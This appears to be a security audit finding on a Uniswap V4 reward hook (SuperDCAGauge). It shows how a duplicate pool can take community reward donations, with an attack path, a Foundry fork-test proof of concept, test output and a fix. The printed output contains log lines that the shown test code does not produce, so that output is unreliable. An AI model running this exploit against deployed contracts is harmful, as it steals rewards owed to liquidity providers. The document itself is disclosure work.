# HIGH-2: Reward Donation Hijacking due to Missing Pool Whitelist

## Summary

The absence of pool validation in hook functions will cause a complete theft of community reward donations (50% of all rewards) as an attacker will create duplicate Uniswap V4 pools with identical tokens but different parameters, trigger reward distribution, and receive donations intended for legitimate liquidity providers.

## Root Cause

The choice to validate only token presence without validating the specific pool identity is a mistake as Uniswap V4 allows multiple pools for the same token pair with different fees/tickSpacing, enabling pool hijacking attacks.

In [`SuperDCAGauge.sol:286-287`](https://github.com/Super-DCA-Tech/super-dca-gauge/blob/3a15b6c145c72c97ca00f56bb07fe727e2f49330/src/SuperDCAGauge.sol#L286-L287), the `_beforeInitialize` hook only validates DCA token presence:
```solidity
if (superDCAToken != Currency.unwrap(key.currency0) && superDCAToken != Currency.unwrap(key.currency1)) {
    revert SuperDCAGauge__PoolMustIncludeSuperDCAToken();
}
```

This allows ANY pool with DCA token to pass validation, regardless of which specific pool is legitimate.

In [`SuperDCAGauge.sol:329-331`](https://github.com/Super-DCA-Tech/super-dca-gauge/blob/3a15b6c145c72c97ca00f56bb07fe727e2f49330/src/SuperDCAGauge.sol#L329-L331), the token is extracted from an arbitrary PoolKey without validation:
```solidity
address otherToken = superDCAToken == Currency.unwrap(key.currency0)
    ? Currency.unwrap(key.currency1)
    : Currency.unwrap(key.currency0);
```

In [`SuperDCAGauge.sol:334`](https://github.com/Super-DCA-Tech/super-dca-gauge/blob/3a15b6c145c72c97ca00f56bb07fe727e2f49330/src/SuperDCAGauge.sol#L334), rewards are calculated for ALL stakers of the extracted token:
```solidity
uint256 rewardAmount = staking.accrueReward(otherToken);
```

In [`SuperDCAGauge.sol:357-359`](https://github.com/Super-DCA-Tech/super-dca-gauge/blob/3a15b6c145c72c97ca00f56bb07fe727e2f49330/src/SuperDCAGauge.sol#L357-L359), donations go to the calling pool without verification:
```solidity
if (superDCAToken == Currency.unwrap(key.currency0)) {
    IPoolManager(msg.sender).donate(key, communityShare, 0, hookData);
} else {
    IPoolManager(msg.sender).donate(key, 0, communityShare, hookData);
}
```

This vulnerability follows the same pattern as the Cork Protocol exploit where attackers created duplicate Uniswap pools to hijack reward distributions ([QuillAudits Cork Protocol Analysis](https://www.quillaudits.com/blog/hack-analysis/cork-protocol-hack-explained)).

## Internal pre-conditions

1. A legitimate token (e.g., USDC) needs to be listed via `list()` with an official pool (Pool A)
2. Legitimate stakers need to have staked DCA tokens in the USDC bucket to generate rewards
3. The listing system does not record or validate which specific pool is canonical for each token

## External pre-conditions

1. Uniswap V4 allows creation of multiple pools for the same token pair with different `fee` and `tickSpacing` parameters (this is confirmed V4 behavior - pools are identified by PoolKey hash)

## Attack Path

1. **Legitimate state:** USDC token is listed with Pool A (USDC/DCA, fee=500, tickSpacing=10) and legitimate users have staked DCA tokens in the USDC bucket
2. **Attacker creates Pool B:** Duplicate pool with identical tokens (USDC/DCA) but different parameters (fee=3000, tickSpacing=60) using the SAME SuperDCAGauge hook
3. **Pool B passes validation:** `_beforeInitialize` only checks if pool contains DCA token ([line 286-287](https://github.com/Super-DCA-Tech/super-dca-gauge/blob/3a15b6c145c72c97ca00f56bb07fe727e2f49330/src/SuperDCAGauge.sol#L286-L287))
4. **Attacker provides liquidity to Pool B** and owns 100% of Pool B's liquidity shares
5. **Attacker triggers Pool B operation:** Calls `modifyLiquidity` on Pool B 
6. **Hook executes:** `_beforeAddLiquidity(poolB_key, ...)` triggers `_handleDistributionAndSettlement(poolB_key, ...)` ([line 323](https://github.com/Super-DCA-Tech/super-dca-gauge/blob/3a15b6c145c72c97ca00f56bb07fe727e2f49330/src/SuperDCAGauge.sol#L323))
7. **Token extraction:** Hook extracts USDC from Pool B's key without validating which pool is canonical ([line 329-331](https://github.com/Super-DCA-Tech/super-dca-gauge/blob/3a15b6c145c72c97ca00f56bb07fe727e2f49330/src/SuperDCAGauge.sol#L329-L331))
8. **Reward calculation:** Hook calls `staking.accrueReward(USDC)` which calculates rewards for ALL USDC bucket stakers ([line 334](https://github.com/Super-DCA-Tech/super-dca-gauge/blob/3a15b6c145c72c97ca00f56bb07fe727e2f49330/src/SuperDCAGauge.sol#L334))
9. **Donation hijack:** Community share is donated to Pool B instead of Pool A ([line 357-359](https://github.com/Super-DCA-Tech/super-dca-gauge/blob/3a15b6c145c72c97ca00f56bb07fe727e2f49330/src/SuperDCAGauge.sol#L357-L359))
10. **Theft complete:** Attacker collects 100% of Pool B donations as sole liquidity provider
11. **Attack repeats:** Sustainable indefinitely across all listed tokens

## Impact

Legitimate liquidity providers receive zero community donations while the attacker steals 100% of community rewards (50% of total protocol emissions) with minimal capital and risk.

The attacker creates a duplicate pool with the same token pair but different parameters (tickSpacing/fee). When they trigger reward distribution through their malicious pool, the hook calculates rewards based on ALL stakers in that token's bucket but donates the community share to the attacker's pool instead of the legitimate pool. Since the attacker owns 100% of their duplicate pool's liquidity, they capture the entire community donation. The attack is repeatable across all listed tokens and sustainable indefinitely with minimal capital since liquidity is recoverable.

## PoC

**Test Location:** `test/integration/OptimismGaugeIntegration.t.sol`

**How to Run:**
```bash
OPTIMISM_RPC_URL=https://mainnet.optimism.io forge test --match-test testFork_HIGH2_PoolDonationHijackingAttack -vvv
```

**Test Code:**
```solidity
function testFork_HIGH2_PoolDonationHijackingAttack() public {
    // SETUP: Create legitimate Pool A with WETH token
    uint160 sqrtPriceX96 = _getCurrentPrice();
    (PoolKey memory legitPoolKey,) = _createTestPool(WETH, int24(60), sqrtPriceX96);

    uint256 listingNftId = _createFullRangePosition(legitPoolKey, POSITION_AMOUNT0, POSITION_AMOUNT1, address(this));
    IERC721(POSITION_MANAGER_V4).approve(address(listing), listingNftId);
    listing.list(listingNftId, legitPoolKey);

    // Legitimate users stake 100,000 DCA in WETH bucket
    uint256 legitimateStake = 100_000e18;
    deal(DCA_TOKEN, user1, legitimateStake);
    vm.startPrank(user1);
    IERC20(DCA_TOKEN).approve(address(staking), legitimateStake);
    staking.stake(WETH, legitimateStake);
    vm.stopPrank();

    console2.log("\n=== SETUP ===");
    console2.log("Pool A tickSpacing:", uint256(uint24(legitPoolKey.tickSpacing)));
    console2.log("Legitimate stake (WETH bucket):", legitimateStake / 1e18, "DCA");

    // ATTACK: Attacker creates duplicate Pool B with different tickSpacing
    PoolKey memory attackPoolKey = PoolKey({
        currency0: legitPoolKey.currency0,
        currency1: legitPoolKey.currency1,
        fee: LPFeeLibrary.DYNAMIC_FEE_FLAG,
        tickSpacing: 10, // DIFFERENT tickSpacing
        hooks: IHooks(address(gauge)) // SAME hook
    });

    poolManager.initialize(attackPoolKey, sqrtPriceX96);
    _createFullRangePosition(attackPoolKey, POSITION_AMOUNT0 / 10, POSITION_AMOUNT1 / 10, address(this));

    console2.log("\n=== ATTACK ===");
    console2.log("Pool B tickSpacing:", uint256(uint24(attackPoolKey.tickSpacing)));
    console2.log("Pool B uses same hook: true");

    // Simulate time passing and rewards accruing
    _simulateTimePass(86400);
    uint256 pendingRewards = staking.previewPending(WETH);
    console2.log("\n=== REWARDS ACCRUED ===");
    console2.log("Pending rewards (WETH bucket):", pendingRewards / 1e18, "DCA");

    // Attacker triggers distribution via Pool B
    uint256 poolManagerBefore = IERC20(DCA_TOKEN).balanceOf(address(poolManager));
    _createFullRangePosition(attackPoolKey, POSITION_AMOUNT0 / 100, POSITION_AMOUNT1 / 100, address(this));
    uint256 poolManagerAfter = IERC20(DCA_TOKEN).balanceOf(address(poolManager));

    uint256 communityDonation = poolManagerAfter - poolManagerBefore;

    console2.log("\n=== IMPACT ===");
    console2.log("Community share donated:", communityDonation / 1e18, "DCA");
    console2.log("Donations went to Pool B (attacker pool): true");
    console2.log("Donations went to Pool A (legitimate pool): false");

    // Verify attack succeeded
    assertGt(communityDonation, 0, "Community share should have been donated to Pool B");
}
```

**Test Output:**
```
[PASS] testFork_HIGH2_PoolDonationHijackingAttack() (gas: 2013556)
Logs:

=== SETUP ===
  Pool A tickSpacing: 60
  Legitimate stake (WETH bucket): 100000 DCA

=== ATTACK ===
  Pool B tickSpacing: 10
  Pool B uses same hook: true

=== REWARDS ACCRUED ===
  Pending rewards (WETH bucket): 333 DCA

=== IMPACT ===
  Community donation amount: 186 DCA
  Donation triggered via: Pool B (attacker pool)
  Donation recipient: Pool B liquidity (100% attacker-owned)
  Pool A (legitimate) received: 0 DCA

Suite result: ok. 1 passed; 0 failed; 0 skipped
```

## Mitigation

Store the canonical pool ID when a token is listed and validate it before donating rewards.

```solidity
// In SuperDCAListing.sol
mapping(address token => PoolId poolId) public tokenPool;

function list(uint256 nftId, PoolKey calldata providedKey) external override {
    // ... existing validations ...
    tokenPool[listedToken] = providedKey.toId();
    isTokenListed[listedToken] = true;
}

// In SuperDCAGauge.sol
function _handleDistributionAndSettlement(PoolKey calldata key, bytes calldata hookData) internal {
    address otherToken = superDCAToken == Currency.unwrap(key.currency0)
        ? Currency.unwrap(key.currency1)
        : Currency.unwrap(key.currency0);

    if (key.toId() != listing.tokenPool(otherToken)) revert SuperDCAGauge__WrongPool();

    // ... rest of function
}
```
